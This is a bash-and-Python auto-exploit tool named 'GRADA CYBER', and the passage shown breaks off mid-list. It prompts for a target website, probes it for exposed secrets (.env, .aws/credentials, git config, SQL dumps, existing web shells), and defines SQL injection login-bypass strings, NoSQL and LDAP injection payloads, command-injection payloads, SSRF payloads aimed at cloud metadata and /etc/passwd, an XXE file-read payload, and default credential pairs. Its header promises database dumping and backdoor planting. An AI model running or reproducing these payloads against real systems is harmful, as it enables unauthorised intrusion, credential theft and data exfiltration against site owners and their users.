#!/usr/bin/env bash
# ================================================================
#  GRADA CYBER - WEB OSINT & AUTO EXPLOIT (PC EDITION)
#  Developer : ZEKAI
#  Org       : GRADA SIBER NUSANTARA
#  Desc      : Sequential Engine (request-budget) + API Exploit
#              + Auth Bypass + Advanced Injection + WAF Bypass
#              + DB Dump + Backdoor + PHP2SHELL
#              + Multi-Stage Proof Validation (Anti-False-Positive)
#  Status    : 85% Development
#  Usage     : bash grada_cyber.sh
# ================================================================

set -o pipefail

R='\033[91m'; G='\033[92m'; Y='\033[93m'; B='\033[94m'
M='\033[95m'; C='\033[96m'; W='\033[97m'; D='\033[2m'; X='\033[0m'

AUTHOR="ZEKAI"
ORG="GRADA SIBER NUSANTARA"
OUTDIR="grada_cyber_out"
REPORT="grada_cyber"
MAX_PAGES=100          # dipakai sebagai BUDGET TOTAL REQUEST (bukan jumlah halaman)
MAX_CRAWL_DEPTH=3
WORKERS=1              # engine sequential: nilai ini dicatat, bukan thread pool
DELAY=0.8
TIMEOUT=15
KEYWORDS="admin,login,password,secret,token,api,key,config,backup,database,user,email,passwd,root,upload,news,berita,dashboard,cpanel,member,pengguna,shell,cmd,exec,jwt,session,auth,oauth"

mkdir -p "$OUTDIR"
chmod 700 "$OUTDIR" 2>/dev/null || true
for f in leaks urls keyword_hits extras github admin_leaks database_dump exploit_log verified_data backdoor_shell bug_report waf_bypass advanced_injection developer_found creds_found api_endpoints auth_bypass unverified validation_detail; do
    : > "$OUTDIR/${f}.txt"
    chmod 600 "$OUTDIR/${f}.txt" 2>/dev/null || true
done
: > "$REPORT"
: > "$OUTDIR/grada_cyber.txt"
chmod 600 "$REPORT" "$OUTDIR/grada_cyber.txt" 2>/dev/null || true

banner() {
cat <<'EOF'
                                                                              --=++**##%%%@@@@@@@@@@@@@@@@@@@@##%%##**+=--
                                                                       -=+*#%%@@@@@@@%%%##****+++++++++++++++***##%%@@@@@@@@@%#*+=-
                                                                 -=*#%@@@@@%%#*++=-                                    -=++*#%%@@@@@%#*+-
                                                            -+*%@@@@@%#*+-            -=-  =**#####%%+         ===-             -+*#%@@@@@%*+
                                                        =*#@@@@@%*+-          =*###@@@@@*  +@@@%%%%@@@*        %@@@+   =##*-          =+*%@@@@%#+-
                                                    =*%@@@@%*=-       =+##*=  -@@@%**+=--  =@@@=   #@@#        @@@@@-  %@@%   #%%*         -+*%@@@@#+-
   -                                            =*%@@@@%*=       =*#%@@@@@@@=  #@@% -=++    @@@#+**%@@#       +@@@@@% -@@@=  +@@@-   #%*+       =*%@@@@#+-
                                             +#@@@@%*=      =*-  *@@@*=  #@@%  -@@%@@@@@=   @@@%%@@@@*-       %@@*#@@%*@@@  -@@@*   +@@@+  -=+-     =*%@@@%*-
                                         -+%@@@%*=        -@@@%   #@@%=+#@@@#=  #@@@-       %@@% -%@@#       -@@@- %@@@@@*  %@@%   -@@@*  *@@@@%#+-     +#@@@%*-
                                       =#@@@%*-     -*%#+  -@@@%   @@@@@%#*@@@* -@@@++*#%%* #@@@  -%@@%-     *@@%  =@@@@@- +@@@-   %@@#  +@@@**%@@@%       +#@@@#+
                                    -*@@@@*=     =*%@@@@@#  -@@@#  =@@@*   +@@@= %@@@@@@%%* +**+    ===-     +*#+   *@@@%  @@@#-  *@@@   %@@%=  *@@@=         +%%@@#=
                                  +%@@@#=      =@@@@*--*=    -@@@%  +@@@*#@@@@%- =+==-                                -=-  *@@@@@%@@@= =- +%@@%*--+=      ==     *@@@%*
                               -*@@@%+         +@@@%--+#%@@@* -%@@#  #@@@%#*=-               += *= =***+ +*+++=              -=*#%%#= *@@%  -*@@@+      +%@@@*-    +#@@@*-
                             -#@@@#=            =@@@@@@@%#@@@# -%@@% -+-         -=++ #* %% -@+ @% @%-+# =+@%*=    %# ++ -            +@@@%*=#@@@=   +#@@@%@@@-      -*@@@#=
                           =#@@@*-                +**+-   +@@@* -*=         -*=+%%@#= #@ -@*=@- %% *%@%*  =@*     +@=-@%=% ##*-         =*%@@@@%- =#@@@%+-@@@+          *@@@%=
                         -#@@@*     =%#=            -#@#*@@@@#         - +@++@-  -@%  =@+ +@*@  #@ *+ *@  +@=     @% %%%%+*% @*+%#*         ++=-*%@@@@@+ %@@#     -%#-    *@@@#-
                       -#@@@*     =%@@@@@#+-        +@@@@@#=        *%%@# %@%@=   *@+  %%  #@%  *% *%%%#  *%-    +@=*@+@#=@-##+%-%*+@-*-       -*%%+=#@@@@%%    -#@@@@-    -*@@@#-
                      *@@@#-       *@@@*#@@@%*=       ==-      -+- -@# -   @@*@#=  @%  +*-  -                    == *=+%-@*#%+%-%++@##*-%%+            #@@@   -#@@@@@#       -#@@@+
                    +@@@#-          +@@%- +@@@@@#=-           -@@@* =@#  #+-@#-**-                                       -++ %#%**#%@++@= +#%#        =@@@= -*@@@#@@@   *@#-   -%@@%=
                  =%@@%=    +#%#=    =%@@#@@%*#@@*-       =@#  +@=%%==@#*@# =-                                                - =++@=##+=-@-=+=%=      -++-*@@@#-*@@= *@@@%*     +@@@#
                 *@@@*    =%@@@@@%+-  =@@@@+   -       -%# =@%- %%%%@#=+=                                                          -+%*=* %*-##--#%-      +%@#- -@@@#@@@%= -*%*    #@@@+
               =@@@%-    *@@@=-*@@@@#- -%@@*      =#@+  =@%#@%@=-@* --                                                                 +%%**@+=##@+   --    -   %@@@@@%=   -#@@%-   =@@@#-
              *@@@*    -%@@@-    +%@@@%= %%=    +%@@%+    #@* #@=+-                                                                       +#+%@*%=   *@@#=     +@@@@%=       #@@@*   -%@@@=
             #@@@+     +%@@@@*-    -%@@@      +@@@%+ ##    *@# -                                                                            + *%-  #= +%@@%=    *@%=      -*@@@@@@%-   *@@@+
           -%@@%-         +%@@@%+  +@@@*    +%@@#-  *#@-    --                                                                                =   +%@-  =%@@#-          +%@@@%+ +@@#    =@@@*
          -@@@*             -*@@@@%@@%-   -%@@%=  -+#**%                                                  -#                                      %=#**=  +%@@#      +#@@@%*-    =-      -%@@#
         =@@@+    =@%%#*=-     =#@@@*    *@@%+   -@%@# #*                                      ----  -=+*#@%                                     #* %%%@    *@@@+    *@@*-         -=+=    %@@%
        =@@@+    -@@@@@@@@@%#*+-  *-   =@@@#     +@-%@  %*                              =#*@*##*****#*+**%@@-                                   ## =@* @=-   -%@@%-   -     =+*#%@@@@@@*    #@@#
       =@@@+     #@@@#==+*%@@@@@@#    *@@@=     %*@=-%% -%#                            *@@@+=--+#=-  - -#@@#                                   %# -@# =@#@     *@@@=    *@@@@@@@@#**@@@@=    %@@#
      -@@@*       -#@@@#-+@@%++#+   -%@@#-     =%*@% -%#  *%=                        -+#%##+++##+   -##  +%=                                 =%+  %# -%@+@=     -%@@*    #%**@@% -#@@@*-      #@@#
      %@@*           *@@@@@#       -@@@+      -+@ =@#  *%- -%#-                    -%*- ===+++**+*-  =%   *@                               -##- =%* -%@+-@+=      *@@%-      =@@@@@@*          %@@*
     %@@*     +*+-     +@@@@#=    +@@@=       *@@* -%%- =%+  =%#=                  @++%@%###%#%#**-   -++=*@*                            =##=  *%= -@#- %@%%       +@@%-     +@@@@*        -   -@@@+
    *%@%    -@@@@@@%*=   =#@%-   +@@@-        +%+@#  *@+  *%+  =#%*-               #@**@%%##***%---+-+=* ++%@#+=                      -*%#=  +%+  *@+  #@+##        =@@@-   +@@@*     =+#%@@+   -@@@=
   =@@@-    %@@#+*%@@@-----=-   +@@@-        +%@==%%- =##-  *%+   +#%*=             =  ----  -=@==+=+-*=***#%@#-                   -*%#+   *%*  +%#  +%%-=@%#        =@@%    +*  =*#@@@@@@@@@=   +@@@
   %@@*    *@@%   -%%@@@@@@=   +@@@-         +%@%  #@+  =%#-  +%#=   =*%#*=                 =@%**#*#***=#-#-%@%*               =+#%#+   -#%+  =%#-  #@# -@@##         =@@%    =@@@@@@@@+= =@@@-   %@@+
  *@@%    -@@@%*=-%@@#****=   -@@%=         -+%=%%+ =%%+  =#%+  -** =+=- =*###*=            #@*%**+***+*+**##%@*           +#%#*+  =++  *=  +##=  *@*- =@%=@*=         +@@%    *%#+-+@@*   #@@%   -@@@-
 -@@@-     +%@@@@@@@%-        %@@+          =@@%-*@#- -#%*- -*%#=     -=*#+   =*##*-       =@%#*#=#=+*=#+#*#+@@#=      -*%#+-   **+-     -*#+- -*%*  =#@*-%@@+          #@@#       *@@@@##%@@@%    +@@#
 *@@#         -+#%@@@@@#+    #@@#            %*%%- +%#=  +%#+- -+= -=+++= =+++#*+-+%%=    -#@#%#+#-**+%=*#+#*%%*     -#%+-+#*++=--++++=  =  -+##=  +%%* =@%*%            %@@+    +%@@%*@@@@%#*      #@@=
 @@@-              =+#@@=   =@@@            ##@=*@%= =#%*=  +##*=      -=#     -+*- =%#-  +@%%-#+=% ** %* %=#+@@#   #%= -*=     =*=      -*#*=  =#%*- =#%++@#%           -@@@-   *@@+   =-          +@@#
+@@#    =%@@@= *#*++=- -    %@@+            +@%@* =#%+- =*##+- -=  -+++**= =+***+-    +@+=##*+#+#*-%=*++=#+#+**+@**%+    -**+++- **+++=     -+##+- =*%#=-#@#@+            *@@*    *                  %@@
%@@=    %@@@% =@@@@@@@%-   +@@%             =+%+%%*  +#%*-  =*##+       -+ --===--      %@#*%****#*+******#*+#-%*#@-      -=++===+        *#+- -+##*= -#@*=%*+             @@%    *@@%%%####**++=    *@@
@%#    -@@@   #@@+++@@@=   %@@+             +@%@*=*%#+- =*##*+- -  -+++**+-====++------*@##*%+#%+##+%+##+**#*#*%+%%%=====-==-    *#+++=   -=****= -+#%#=-#@#@*             *@@+   -%%@@@@@@@@@@@@*   -@@
@@#    #@@%   =++  +@@%   -@@@               #%+#@#=-+*##+=  =+**   =+++++-=++*++*@*++++++++++++++++*@#++++++++++++++++*@*+**+++=**+++-  -+= -=**#*+-=*%%**%%              -@@%       @@@- -+#@@@%    %@
@@+    %@@@@%###**+@@@*   *@@*               #@%#==*##*= =+****+=        =--=++++#@- -          -    @+      -== -     -@#*+++= -        -+**+=- =+#%*+-+%#%%               %@@-      *@@%%@@@@#+-    *@
@@-     *%%@@@@@@@@@@@    %@@=                ##=#%#+--+*#**=-  -   -=++*+- =++++#@- %         #+    @=   ==*+--+++*+  -@#+++=- =+++++    -=+****+=-=*%%*=#%-               +@@*    +#@@@@@#+-        =@
@@            -==+**+     @@@                 ##%*--+###*= -=+**++   -=++**= -=+*#@-+#         -%-   @= -++=++++=+ =**--@#+++= +**++=   -**+=  =+###*= -*@%%=               =@@%    #@@%*=             @
@%                       -@@#                 +@#%@#+   =+####*+=-     -=+**- -++#@-++==+***+==++-   @+ *-- =-=#=+= --*-@#+=  -#*+=-    =+*####*=-  =*%@#*%#                 @@@    ==                 @
@%                       +@@#                  *%*=+*#%#*+-  -==+++   ===  -*=--+#@- -**@@@@@%++     @=-#%=#-**+#++++**-@#+- +*-  -=-  -==-   -=+#%%#+=-*%#=                 @@@                       %
@#                       +@@*                  #@@@#+   =+*##*******+   =++= -+ -*@-   -#@@@*%#######@%#######* * --=- -@# -*--+*+=  -+******#*+=-  -+#@@@%-                 %@@                       #
#=                       +@@*                   +%%##%%#+=-        -      =+*+-**=@-    -@@@=@@@@@@@@#@@@@@@@@+=-+**   -@**+-+*+=             -=+*#%%#**%*                   #%%                       *
@%                       +@@#                    #%@%*--=+*****++******-    =+*==%@-    -#@#-@@@@@@@# #@@@@@@@         -@#==*+=    -*****++****+==- +#%@#-                   @@@                       #
%@            *-         -@@%                     +@%##%##*++==----=+++**=    =+=*@-         @@%%%%#   #%%#%@@         -@*=+=    +**++===-====+*#%%%#%@%=                   -@@@           *           #
@@-          -@%          @@@                       +##*---=++++++====-  =*+   -++@%%%%%%%##%@%%*-        *%@@%%%%%%%%%%@*+-   ++-  -======++===- +#%*=                     +@@%          #@+          %
%@=     =++++%@@#++++=    %@@=                      -%%%@@%#**++++++*****=  =*=  =@ -=++=    @@@@@+     *@@@@%    ==+  -@+  =*= -+*****++++++*##@@%##*                      *@@*    -++++*@@@++++=     @
@@*      =#@@@@@@@@#+     *@@*                        *##*+=======--  -=+##*==**+-@-*+##*+=+=#@@@@- =#+ -@@@@# +#*%*%#--@-+**=+*#*+-   --=====-=+*##=                       @@@-     =*@@@@@@@@%*-    -%
@@%        =@@@@@@-       -@@@                          *@@@%###***##**+=+*##+-=*#@#-*+=*%=**+@@@##@@@@@#*@@%=#+%= =#**+@#*=-+##*==+*****####%%%@@+                        =@@#         %@@@@@*       +%
@@@-       #@%+*%@#        %@@+                          =*###++==++*###*+- =##+-=%@-=+#+ ##*=-#@@@@@%@%@@@#+=*#-  *+*+@@+-+##+ -+*###*+++++*###*-                         #@@=        +@@#+%@@-      #@
#@@*      -*-    -*=       =@@%                             =%@%*+=-- -=+*#*+ -+#* %% ==+#*=%*+==%@@@#@%@%+**%=   ***+#@-+#*- +*##++---=++#@@#                            -@@%         *=    -++     -@%
=@@%                        %@@+                              -+*#@@@#*+-  =*##= +%*#%-*+++#-**#+--*%%@*--+#*-   +*#+*%+%* =*#*=  -+*#%@@#*+-                             %@@+                       +@%
 %@@=                       =@@@-                                -+***#*%%%*==*#%@*+%#%=*=*-*#=%=+   @  =+*+-  -+**=#@##*@%#+=+*%@%*####+-                               +@@%                        %@@
 +@@%                        +@@%                                      -*#***+=-%#=%+#*@++++#+=*@#+* @ -+#*  -*+#=+%##+%+*@==+***#*-                                    =@@@-                       +%@#
  %@@+                        %@@*                                             #@+*+-%##%#+=++*@-*+% @-=*#*=**#*+###*#*=%+@#                                            %@@+                        %@@=
  =@@@                         %@@+                        +%*-               *%%+%+@-+#%*%%+--+**%# @-=*+*+*+*%%###%-%#%*%%#                +#*                       %@@*                        *@@#
   *@@#                        -@@@*                       -@%%#-             -@*+##%+%#%#*=#@#+     @-    +#@%-+#%#@**%#*+@-             -*%#@-                      #@@#                        =@@@-
    %@@+                        -%@@*                 -***+==@-+@*           -%+-+###@#+-   @%=#@%*+-@==*%@#=%@-  -+#@%%**-+@-           +@+ %+-+***=                #@@#                         @@@+
    =@@@=                        -%@@#                 =%@*+#%* -#%-        -%= -+#@#-     +#*%+=+*#%#%%*=*=%+*%      *@%+- =@=         #%- =@#*+%@*               -%@@#                         #@@%
     +@@%                          #@@%-                 =%#-     *@+++    =%- =+%%=      -@-*=#*+* *** #*+*+* %+      -#%*+ -%+    =+=%#      *@*                =@@@*                         +@@@-
      #@@#                          +@@@*                  +@*    =@#=+%*-*%-++%%=        #*-++=*-*** *#* #+++=+@-       -%%*+-%* +%*+#@=    =@*                 *@@%=                         +@@@=
       #@@%                          -%@@%=                  #%- *%=   =%%+ +%@+         +@ * # ***-#** #** * * ##         +@%+ +%@+   =%#  #%-                =%@@#                          =@@@=
        %@@#                      -=   +@@@#-                 +@%@@#*%@*-- +*+%=        -@==+-* #  %# #%  * + -+ %+        +%++* --#@#**@@%@#                 #@@@+                          =@@@+
         %@@%                    =@@#-   *@@@*                 -#%=@%###%*%+=+#%*=      %+ * *- #  #-#=#  * -* * =@=     -*%#+==#*%###%@+@%=                +@@@#     **-                   =@@@+
          #@@%                 +%@@@@@+   -%@@@+                   -#%@=%* +**--=*%#+= *% += #  #  # * *  #  # -* #@ -+#%#+-= **=+%+%%%=                  =%@@%-    =%@@@#-                =@@@+
           #@@%-             +%@@@@@*-      =%@@@+                   -+#%#+=++*+*=-==*#@#*#-=+ -*  % * #  *= +* **#@##+- ==*#+=-=#@%*-                  -%@@@+     #@@@%=                 +@@@+
            *@@@=         -*@@@@@@*      *+   =%@@@#-                    =#%#= +=+=#==+ =++######**%+#+%+*#%##%#*+-=- #   *-+=*%#=                    =#@@@+     *@@@@%=                 *@@@=
             +@@@#     -+#@@@@@@@@@#-  =%@@@+   -#@@@%+                     -*##*=--+=+#-#+-+=  =-=++++=+=-- =- +--+**=*==*#%*=                    -*@@@%+     *@@@@@@@@%+             -%@@%-
              -%@@%-   -#@@@@#= =%@@@#%@@@@@*=     +%@@@#=                      =*###*====-+++ +#   # # +=*#=*-++-===+*##*=                      =#@@@#=      +@@@* -#@@@%%#=         *@@@*
                +@@@*    -%%-     +@@@%%@@+          -*@@@@*=                       ####%##*+++-+-  + ==---==+**#%###*%                       =*@@@%+     +++=  ++    -*@@@@@%*=     #@@@+
                 -%@@%-          +%%@@@%+         ++    =#@@@%*-                   +%-=-%-+=*#*##@#%#%#%#%%####-+=%--=##                   =*@@@@#=     +@@@@@#          *@@@@%-   +@@@#
                   *@@@*      -+%@@@@@+         +%@@@#=    +#@@@%#=               =@*+#@%=-+@== +%-- % --** =-@+ =%@#*+@+               =#@@@@#=     +#@@@%%@%+            +@+    #@@@=
                    -#@@@+     *@@@@+        =#@@@@@@@@@=     =#%@@@%*=           +#*+-%#*##@==#@%--#%%-=*@#=-%####@-=+**           =*%@@@%*=      +@@@@#=  -=*###-             *@@@*
                      =%@@%=    -##       -*@@@@@%*=@@@@         -+#@@@@%#+=          -*+- +@#*-+@#%= =##@+-*#@# -=+-          -+#%@@@@#+-     -   @@@@%- +#@@@@@@@*          +%@@%-
                        +@@@%=          +%@@@@@#=  #@@@*             -+*#@@@@@#*+=               +-     -=               -=*#%@@@@%#+-     -*%@%   =@@@@@@@@@#+*@@@@@       =%@@@+
                          *@@@%=     -%@@@@@@@@@*=+@#@%       *#%@#*=     -+*#%@@@@@%##*+==-                   -==++**#@@@@@@%#+-      =+  +%@@@%-   #@@@%*=   -*@@@*     =%@@@+
                           -#%@@#-     +%@%= =#@@@@%@@=      *@@@@@@@@%*+-      -+*#%%@@@@@@@@%%#%######%%%@@@@@@@@@@@%#*+=         =%@@@    %@@%@=       +%==#@@@%+    =%@@%*
                             -*@@@#+     -     -*@@@@%      +@@@@#+*%@@@@@%             -=++*####%%%%%%%%%%###**++=-        -=+     =@@@@     %@%@@=    =@@@@@@@#=    =%@@@*
                                *@@@@*-         #@@@@=     +@@@@#     *@@@@#   +@%##*-                              -=+- -#@@@@#     @@@@=     #@@@@*    +%%@%+     *%@@%+
                                  +%@@%+=      =%@@@#     +@@@@%      #%@@@-   +@@@@+   =%@%%#*  +************#  =%@@@@    *@@@@@=   %@@@+      *@@@@#-          =#@@@#=
                                    -*@@@%+-      =#*    =@@@@%          =-    @@@%% -*@@@@@*=   %@@@@@@@@@@@@@-  +@@@@=    -#@@@@*  *@@@*       +@@@@@+      -*%@@@*-
                                       =#@@@%*=          *@@@@*=    **=-      =%%@@#%@@@@#+      +===+@@@%+-- =    @@@@%      +@@@@%-+@@@#        *%*=     -*%@@@#=
                                          =%@@@@*-        *@@@@@@%*#@@@@*     #@@@@@@@@@-             @@@@+        #@@@@=       #@@@@*@@@#              -*%@@@%+
                                            -+%@@@@#+-      -+#%@@@@@@@%     -@%@#%#@@@@#             @@@@*        =@@%%*        +@@@@@@@@           =*%@@@%*-
                                 -              +#%@@@%#+        =*##*+-     #@@@@- -@@@@%            @@@@*         @@@@@-        -#@@%#*=       =*%@@@@#+
                                                   -+#@@@@%#+-              *@@@@#   -@@@@@-          @@@@#         +@@@@*          =        =*%@@@@%*=
                                                       -+#%@@@@#*+-          =++**    =@@@@%-         @@@@#         =@@@%%=             =+#@@@@@#*=
                                                            =*#@@@@@%**+-              -=+**#-       =%%%%#=        --           -=+*#%@@@@%#+-
                                                                -+*#@%%%@@%#*+=-                                           =+*#%@@@@@@%#+-
                                                                      =+*#%@@@@@@@%##**+===--                 --==++**#%@@@@@@@%%#+=-
                                                                             =++*##%@@@@@@@@@@@@@%%@@@@@@%%%@@@@@@@@@@@%#*++=-
                                                                                       --=+++****#*##*####****+++=--
EOF
echo ""
echo -e "${M}  GRADA CYBER - WEB OSINT & AUTO EXPLOIT   |  ${ORG}  |  Dev: ${AUTHOR}${X}"
echo -e "${D}  ------------------------------------------------------------${X}"
echo -e "${Y}  [!] STATUS: MASIH TAHAP PENGEMBANGAN (85%)${X}"
echo -e "${D}  [!] Verifikasi multi-stage: temuan tidak valid masuk unverified.txt${X}"
echo -e "${D}  ------------------------------------------------------------${X}"
echo ""
}

log() {
    local tag="$1"; local msg="$2"; local col="${3:-}"
    printf "${D}%s${X} %b[%s]%b %s\n" "$(date +%H:%M:%S)" "$col" "$tag" "$X" "$msg"
}

check_deps() {
    log "CHECK" "memeriksa dependencies..." "$C"
    local need_apt=()
    local need_pip=()
    command -v curl >/dev/null 2>&1 || need_apt+=("curl")
    command -v python3 >/dev/null 2>&1 || need_apt+=("python3")
    command -v git >/dev/null 2>&1 || need_apt+=("git")
    command -v openssl >/dev/null 2>&1 || need_apt+=("openssl")
    command -v jq >/dev/null 2>&1 || need_apt+=("jq")
    command -v nmap >/dev/null 2>&1 || need_apt+=("nmap")

    if [ ${#need_apt[@]} -gt 0 ]; then
        log "APT" "install: ${need_apt[*]}" "$Y"
        sudo apt-get update -qq 2>/dev/null
        sudo apt-get install -y -qq "${need_apt[@]}" 2>/dev/null
    fi

    command -v sqlmap >/dev/null 2>&1 || need_pip+=("sqlmap")
    command -v ffuf >/dev/null 2>&1 || log "INFO" "ffuf tidak ada (opsional)" "$D"
    command -v nuclei >/dev/null 2>&1 || log "INFO" "nuclei tidak ada (opsional)" "$D"
    command -v nikto >/dev/null 2>&1 || log "INFO" "nikto tidak ada (opsional)" "$D"

    if command -v python3 >/dev/null 2>&1; then
        python3 -c "import requests" 2>/dev/null || need_pip+=("requests")
        python3 -c "import bs4" 2>/dev/null || need_pip+=("beautifulsoup4")
        python3 -c "import urllib3" 2>/dev/null || need_pip+=("urllib3")
        python3 -c "import lxml" 2>/dev/null || need_pip+=("lxml")
    fi

    if [ ${#need_pip[@]} -gt 0 ]; then
        log "PIP" "install: ${need_pip[*]}" "$Y"
        if command -v pip3 >/dev/null 2>&1; then
            pip3 install --quiet "${need_pip[@]}" 2>/dev/null || \
            pip3 install --quiet --break-system-packages "${need_pip[@]}" 2>/dev/null || \
            python3 -m pip install --quiet "${need_pip[@]}" 2>/dev/null || \
            python3 -m pip install --quiet --break-system-packages "${need_pip[@]}" 2>/dev/null
        else
            sudo apt-get install -y -qq python3-pip 2>/dev/null
            pip3 install --quiet "${need_pip[@]}" 2>/dev/null || \
            pip3 install --quiet --break-system-packages "${need_pip[@]}" 2>/dev/null
        fi
    fi

    python3 -c "import requests,bs4,urllib3" 2>/dev/null || {
        log "DEP" "gagal install python deps" "$R"
        exit 1
    }
    log "CHECK" "semua dependencies OK" "$G"
}

ask_target() {
    echo -e "${C}  [?] Masukkan link target (contoh: https://gradasibernusantara.go.id)${X}"
    echo -e "${D}      Format: http:// atau https:// ...${X}"
    echo ""
    while true; do
        read -r -p "  target> " TARGET
        TARGET="$(echo "$TARGET" | tr -d '[:space:]')"
        if [ -z "$TARGET" ]; then
            echo -e "${R}  [!] tidak boleh kosong${X}"
            continue
        fi
        if [[ ! "$TARGET" =~ ^https?:// ]]; then
            if [[ "$TARGET" =~ ^[a-zA-Z0-9.-]+\.[a-zA-Z]{2,} ]]; then
                TARGET="https://$TARGET"
                echo -e "${D}  [i] auto -> $TARGET${X}"
            else
                echo -e "${R}  [!] format tidak valid${X}"
                continue
            fi
        fi
        break
    done

    log "PING" "cek koneksi target..." "$C"
    local code
    code=$(curl -s -o /dev/null -w "%{http_code}" --connect-timeout 8 --max-time 15 -L "$TARGET" 2>/dev/null)
    if [ "$code" = "000" ] || [ -z "$code" ]; then
        echo -e "${R}  [X] TARGET TIDAK BISA DIKUNJUNGI (TIMEOUT / DOWN / FIREWALL)${X}"
        echo -e "${R}  [X] ${TARGET} -> status: ${code:-000}${X}"
        echo ""
    else
        echo -e "${G}  [✓] TARGET BISA DIKUNJUNGI (HTTP ${code})${X}"
        echo ""
    fi

    echo -e "${G}  [+] target  : ${TARGET}${X}"
    echo -e "${G}  [+] report  : ./${REPORT}${X}"
    echo -e "${G}  [+] outdir  : ./${OUTDIR}/${X}"
    echo -e "${Y}  [+] mode    : SEQUENTIAL + REQUEST-BUDGET + MULTI-STAGE VERIFY${X}"
    echo -e "${Y}  [+] status  : 80% DEVELOPMENT${X}"
    echo ""
}

run_engine() {
python3 - "$TARGET" "$OUTDIR" "$MAX_PAGES" "$WORKERS" "$DELAY" "$KEYWORDS" "$REPORT" "$TIMEOUT" "$MAX_CRAWL_DEPTH" <<'PYEOF'
import sys, os, re, time, random, json, threading
from datetime import datetime
from urllib.parse import urljoin, urlparse, parse_qs
import requests
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry
from bs4 import BeautifulSoup
import warnings
warnings.filterwarnings("ignore")

TARGET, OUTDIR, BUDGET, WORKERS, DELAY, KEYWORDS, REPORT, TIMEOUT, MAX_DEPTH = sys.argv[1:10]
BUDGET = int(BUDGET)
WORKERS = max(1, int(WORKERS))
DELAY = float(DELAY)
TIMEOUT = int(TIMEOUT)
MAX_DEPTH = int(MAX_DEPTH)
KEYWORDS = [k.strip().lower() for k in KEYWORDS.split(",") if k.strip()]

C = {"R":"\033[91m","G":"\033[92m","Y":"\033[93m","B":"\033[94m",
     "M":"\033[95m","C":"\033[96m","W":"\033[97m","D":"\033[2m","X":"\033[0m"}

def log(tag, msg, col=""):
    print(f"{C['D']}{datetime.now().strftime('%H:%M:%S')}{C['X']} {col}[{tag}]{C['X']} {msg}", flush=True)

UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:122.0) Gecko/20100101 Firefox/122.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36",
]

PATHS = [
    "/.env","/.git/config","/.git/HEAD","/config.php","/wp-config.php",
    "/backup.zip","/backup.tar.gz","/db.sql","/dump.sql","/.htaccess",
    "/.htpasswd","/server-status","/phpinfo.php","/info.php",
    "/composer.json","/package.json","/.aws/credentials","/debug.log",
    "/error.log","/admin/","/administrator/","/api/","/api/v1/",
    "/swagger.json","/openapi.json","/robots.txt","/sitemap.xml",
    "/dashboard/","/admin/login/","/admin/index.php","/wp-admin/","/wp-login.php",
    "/cpanel/","/upload/","/uploads/","/admin/upload/","/admin/news/",
    "/panel/","/manage/","/user/","/users/","/member/","/members/",
    "/database.sql","/backup.sql","/user_db.sql","/users.sql","/data.sql",
    "/shell.php","/cmd.php","/eval.php","/backdoor.php","/upload.php",
    "/filemanager/","/phpmyadmin/","/pma/","/config.bak","/web.config",
    "/actuator/env","/graphql","/api/users","/api/admin","/api/login",
    "/credentials.json","/service-account.json","/settings.py","/local_settings.py",
    "/database.yml","/config.inc.php","/vendor/autoload.php",
    "/storage/logs/laravel.log","/api/v2/","/api/v1/auth","/api/v1/user",
]

SIGS = {
    "/.env":["APP_KEY","DB_PASSWORD","DB_HOST"],
    "/.git/config":["[core]","repositoryformatversion"],
    "/.git/HEAD":["ref:","refs/heads"],
    "/wp-config.php":["DB_NAME","DB_PASSWORD"],
    "/config.php":["password","dbname"],
    "/composer.json":["require","name"],
    "/package.json":["dependencies","name"],
    "/.aws/credentials":["aws_access_key_id","aws_secret_access_key"],
    "/phpinfo.php":["PHP Version","php.ini"],
    "/info.php":["PHP Version","php.ini"],
    "/debug.log":["error","warning"],
    "/error.log":["error","warning"],
    "/swagger.json":["swagger","paths"],
    "/openapi.json":["openapi","paths"],
    "/server-status":["Apache Server Status","requests currently"],
    "/.htpasswd":[":"],
    "/db.sql":["INSERT INTO","CREATE TABLE"],
    "/dump.sql":["INSERT INTO","CREATE TABLE"],
    "/backup.sql":["INSERT INTO","CREATE TABLE"],
    "/database.sql":["INSERT INTO","CREATE TABLE"],
    "/user_db.sql":["INSERT INTO","CREATE TABLE"],
    "/users.sql":["INSERT INTO","CREATE TABLE"],
    "/data.sql":["INSERT INTO","CREATE TABLE"],
    "/shell.php":["eval","system","shell_exec"],
    "/cmd.php":["eval","system","shell_exec"],
    "/backdoor.php":["eval","system","shell_exec"],
    "/actuator/env":["spring","activeProfiles"],
    "/credentials.json":["private_key","client_email"],
    "/service-account.json":["private_key","client_email"],
    "/local_settings.py":["DATABASES","SECRET_KEY"],
    "/database.yml":["adapter","database"],
    "/settings.py":["SECRET_KEY","DATABASES"],
    "/config.inc.php":["dbpass","dbuser"],
}

SQLI_ERRORS = [
    "you have an error in your sql syntax","warning: mysql","unclosed quotation mark",
    "quoted string not properly terminated","pg_query","sqlite error","ora-0",
]

SQLI_AUTH_BYPASS = [
    ("admin' -- ", "x"), ("admin' OR '1'='1", "x"),
    ("' OR '1'='1' -- ", "x"), ("' OR 1=1--", "x"),
    ("admin'/*", "x"), ("admin' #", "x"),
]

NOSQL_PAYLOADS = ['{"$ne": ""}','{"$gt": ""}','{"$regex": ".*"}','{"$where": "1==1"}']
NOSQL_ERRORS = ["mongoerror","bson","e11000","mongodb","cast to objectid"]
LDAP_PAYLOADS = ["*)(uid=*))(|(uid=*", "admin)(&)", "*()|&", "*)(|(password=*))"]
LDAP_ERRORS = ["ldap","invalid dn syntax","ldap_search","ldap_bind"]
RCE_PAYLOADS = [";id", "|id", "&&id", "`id`", "$(id)", ";whoami", "|whoami"]
RCE_MARKERS = ["uid=", "gid=", "root", "www-data", "nobody"]
SSRF_PAYLOADS = ["http://127.0.0.1","http://localhost","http://169.254.169.254/latest/meta-data/","file:///etc/passwd"]
SSRF_MARKERS = ["root:x:0:0","meta-data","ami-id","redis_version"]
XXE_PAYLOAD = '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>'

CREDS = [
    ("admin","admin"),("admin","password"),("admin","123456"),("admin","admin123"),
